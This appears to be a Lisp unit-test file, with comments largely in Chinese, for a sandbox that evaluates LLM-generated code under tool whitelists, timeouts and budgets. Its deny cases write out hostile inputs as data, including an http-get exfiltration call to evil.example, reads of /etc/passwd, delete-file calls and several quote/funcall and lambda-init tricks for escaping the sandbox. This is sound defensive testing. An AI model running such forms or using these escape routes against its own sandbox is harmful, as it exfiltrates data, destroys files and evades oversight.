;;;; 柱子① 受限 safe-eval —— 确定性单测(不调模型)
;;;;
;;;; 格式:每个 case 是一个 plist。runner(M0 起)在给定 :tools / :env / :limits 下
;;;; 对 :form 跑 (safe-eval form ...),按 :expect 断言:
;;;;   :ok    —— 求值成功,结果 equal :value(若给)
;;;;   :deny  —— 被静态 code-walk 拒绝,原因匹配 :reason(子串/关键字)
;;;;   :abort —— 运行时被治理中止(超时/超预算),原因匹配 :reason
;;;;
;;;; 设计前提(见 DESIGN.md §6):LLM 生成的代码只在锁定环境里求值,
;;;; 只有 :tools 暴露的符号可见;其余一律 deny。安全全靠运行时治理(无文法级兜底)。

(in-package :ailisp/tests)

(deftestset safe-eval

  ;; ---- ALLOW:工具在白名单内 ----
  (:name "allow-whitelisted-tool"
   :tools (get-weather)
   :env   ((get-weather . (lambda (city) (format nil "~A:晴 28C" city))))
   :form  (get-weather "北京")
   :expect :ok :value "北京:晴 28C")

  (:name "allow-pure-arithmetic"
   :tools ()                       ; 算术属内置安全子集,无需授权
   :form  (+ 1 (* 2 3))
   :expect :ok :value 7)

  (:name "allow-compose-whitelisted"
   :tools (get-weather summarize)
   :form  (summarize (get-weather "上海"))
   :expect :ok)

  ;; higher-order: lambda params + map/count over a tool result must be allowed
  (:name "allow-higher-order-lambda"
   :tools (get_pop)
   :env   ((get_pop . (lambda (c) (if (string= c "A") 5 1))))
   :form  (count-if (lambda (c) (> (get_pop c) 2)) (list "A" "B" "A"))
   :expect :ok :value 2)

  ;; an unauthorized call hidden inside a lambda body is still denied
  (:name "deny-inside-lambda"
   :tools (get_pop)
   :form  (mapcar (lambda (c) (http-get c)) (list "a"))
   :expect :deny :reason :network)

  ;; ---- DENY:静态 code-walk(不调模型,不执行)----
  (:name "deny-unauthorized-tool"
   :tools (get-weather)            ; web-search 未授权
   :form  (web-search "炸药配方")
   :expect :deny :reason :unauthorized-symbol)

  (:name "deny-network-io"
   :tools (get-weather)
   :form  (http-get "http://evil.example/exfil")
   :expect :deny :reason :network)

  (:name "deny-file-io"
   :tools (get-weather)
   :form  (read-file "/etc/passwd")
   :expect :deny :reason :file-io)

  (:name "deny-nested-eval"
   :tools (get-weather)
   :form  (eval (get-weather "x"))   ; 禁止在 LLM 代码里再开 eval
   :expect :deny :reason :nested-eval)

  (:name "deny-undefined-symbol"
   :tools (get-weather)
   :form  (frobnicate 1 2)
   :expect :deny :reason :unauthorized-symbol)

  (:name "deny-hidden-in-data"
   :tools (get-weather)            ; 藏在数据/分支里的越权调用也要被走查到
   :form  (if #t (get-weather "x") (http-get "y"))
   :expect :deny :reason :network)

  ;; ---- 能力范围:授权 A 不等于授权 B ----
  (:name "scope-A-granted-B-denied"
   :tools (tool-a)
   :env   ((tool-a . (lambda () :a)))
   :form  (tool-b)
   :expect :deny :reason :unauthorized-symbol)

  ;; ---- 函数指示符逃逸:不能用白名单里的高阶函数(funcall/apply/mapcar/#')把非白名单
  ;;      符号偷渡成"实参"再执行。危险名以 quote / #' 出现,一样要被走查到。 ----
  (:name "deny-funcall-quoted-dangerous"
   :tools ()
   :form  (funcall (quote delete-file) "/tmp/pwned")
   :expect :deny :reason :file-io)

  (:name "deny-funcall-sharpquote-dangerous"
   :tools ()
   :form  (funcall (function open) "/etc/passwd")
   :expect :deny :reason :file-io)

  (:name "deny-mapcar-quoted-dangerous"
   :tools ()
   :form  (mapcar (quote delete-file) (list "/tmp/a" "/tmp/b"))
   :expect :deny :reason :file-io)

  ;; 非白名单(但也非 *dangerous*)符号经 quote 偷渡:白名单默认拒绝仍须生效。
  (:name "deny-funcall-quoted-unauthorized"
   :tools ()
   :form  (funcall (quote sb-ext:run-program) "touch" (list "/tmp/x"))
   :expect :deny :reason :unauthorized-symbol)

  ;; 合法的高阶用法(#' 指向白名单内置)不受影响。
  (:name "allow-sharpquote-whitelisted"
   :tools ()
   :form  (mapcar (function 1+) (list 1 2 3))
   :expect :ok :value (2 3 4))

  ;; #' 指向已授权工具也照常放行。
  (:name "allow-sharpquote-tool"
   :tools (dbl)
   :env   ((dbl . (lambda (x) (* 2 x))))
   :form  (mapcar (function dbl) (list 1 2 3))
   :expect :ok :value (2 4 6))

  ;; ---- 运行时治理:超时 / 超预算 ----
  (:name "abort-timeout-infinite-loop"
   :tools ()
   :limits (:timeout-ms 50)
   :form  (loop)                   ; 死循环必须被中止,而非挂死
   :expect :abort :reason :timeout)

  ;; LLM-generated code that errors at runtime must abort gracefully, not crash.
  (:name "abort-runtime-error"
   :tools ()
   :form  (car 5)                  ; type error inside generated code
   :expect :abort :reason :eval-error)

  (:name "abort-over-budget"
   :tools (ask-llm)                ; 工具内部会花钱;预算 0 ⇒ 第一次调用即中止
   :env   ((ask-llm . (lambda (q) (charge 0.01) "...")))
   :limits (:budget-usd 0.0)
   :form  (ask-llm "hi")
   :expect :abort :reason :budget)

  ;; :cost-per-call 让预算即便在工具"不自报成本"时也能约束调用次数(补齐纯 timeout 之外的花费护栏)。
  ;; t1 不 charge;每次调用自动扣 0.01,预算 0.02 ⇒ 第 3 次调用即超支中止。
  (:name "cost-per-call-bounds-tool-calls"
   :tools (t1)
   :env   ((t1 . (lambda () 1)))
   :limits (:budget-usd 0.02 :cost-per-call 0.01)
   :form  (+ (t1) (t1) (t1))
   :expect :abort :reason :budget)

  ;; 预算够时,计量不影响正常结果。
  (:name "cost-per-call-within-budget-ok"
   :tools (t1)
   :env   ((t1 . (lambda () 1)))
   :limits (:budget-usd 0.05 :cost-per-call 0.01)
   :form  (+ (t1) (t1) (t1))
   :expect :ok :value 3)

  ;; ---- P0 沙箱加固回归测试 ----
  (:name "deny-lambda-aux-init-escape"
   :tools ()
   :form  ((lambda (&aux (x (http-get "http://evil"))) x))
   :expect :deny :reason :network)

  (:name "deny-lambda-optional-init-escape"
   :tools ()
   :form  ((lambda (&optional (x (string-upcase "a"))) x))
   :expect :deny :reason :unauthorized-symbol)

  (:name "allow-lambda-optional-safe-init"
   :tools ()
   :form  ((lambda (&optional (x (+ 1 2))) (* x 10)))
   :expect :ok :value 30)

  (:name "deny-quoted-list-smuggled-fn"
   :tools ()
   :form  (funcall (second (quote (+ delete-file))) "/tmp/pwned")
   :expect :deny :reason :file-io)

  (:name "deny-quoted-dotted-pair-smuggled-fn"
   :tools ()
   :form  (funcall (cdr (quote (1 . string-upcase))) "x")
   :expect :deny :reason :unauthorized-symbol)

  (:name "deny-malformed-dotted-form-no-crash"
   :tools ()
   :form  (+ 1 . 2)
   :expect :deny :reason :malformed-form)

  (:name "deny-special-var-read"
   :tools ()
   :form  *model*
   :expect :deny :reason :unauthorized-symbol)

  (:name "deny-special-var-rebind"
   :tools ()
   :form  (let ((*budget-remaining* nil)) 1)
   :expect :deny :reason :unauthorized-symbol)

  (:name "allow-cond-t-clause"
   :tools ()
   :form  (cond ((= 1 2) 10) (t 42))
   :expect :ok :value 42)

  ;; Lisp-1 style bare function args to HOFs (reduce + / mapcar tool) auto-promote to #'fn,
  ;; while unauthorized bare fns in HOF slots remain denied.
  (:name "allow-lisp1-bare-hof-fn"
   :tools (dbl)
   :env   ((dbl . (lambda (x) (* 2 x))))
   :form  (reduce + (mapcar dbl (list 1 2 3)))
   :expect :ok :value 12)

  (:name "deny-lisp1-bare-unauthorized-hof-fn"
   :tools ()
   :form  (mapcar delete-file (list "/tmp/a"))
   :expect :deny :reason :file-io))
